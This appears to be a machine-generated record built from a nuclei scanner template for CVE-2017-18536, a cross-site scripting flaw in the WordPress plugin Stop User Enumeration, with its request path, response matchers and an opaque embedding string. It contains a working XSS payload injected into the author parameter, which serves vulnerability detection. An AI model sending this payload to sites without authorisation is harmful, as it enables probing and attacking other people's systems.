# Slot: 7aaea6c7cabdeaa0
## Domain
security/nuclei/medium

## Invariant
WordPress Stop User Enumeration <=1.3.7 - Cross-Site Scripting

## Context
tags: cve2017, cve, wpscan, wordpress, xss, wp-plugin, fullworks, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2017/CVE-2017-18536.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?author=1%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E']

## Gate
- word part=body values=['forbidden - number in author', '</script><script>alert(document.domain)</script>'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
8en78Qz4AP4AAw4CDg348/MT+f4SCPvo3gv66vfH/fsC8h/3+QMBHP8K+AIL8QP8BP8K7QgaAfoaCe0KAvzBG/YV/vPqB/QLBh8LDwX8DgP8CAn6BgANCR36+NwdCObuGPPnf/EB9OgQBPDm/AkGAyXgAeYDAw0HCvsaBhIWDCUIFwgL+Q4EAQcQF/b5D/roBjHjCf7z+x7o/uUfGf7zBREH7yUG4AwK9+/89/LxB/34HBEQ5vvsDfwH//MhHvnt4/UGCvMBDecpBQIP8RP49ATv7QP/9fz+5yEXEewH+InzAQTu6gjr8xcSBunq//wU3vkG/Pf+6P4HLw4C+AENB9v/FO37DQj7CwXlFej58gsBCP0GEgnx6/zz9Qju+vsH/QfzLPnvKw37CArt9uwC/vwT/wkQBQATDADz2+kT8qH+DhUEDQHc8fPqIPwBBxMGAwcJ//FDFgP2/g4HCN33Iv4GBRP5Hf3oBfPzBucM/gwHBgf2AwIP9eb6APv9ABHz

## Metadata
- source: marked
- severity: medium
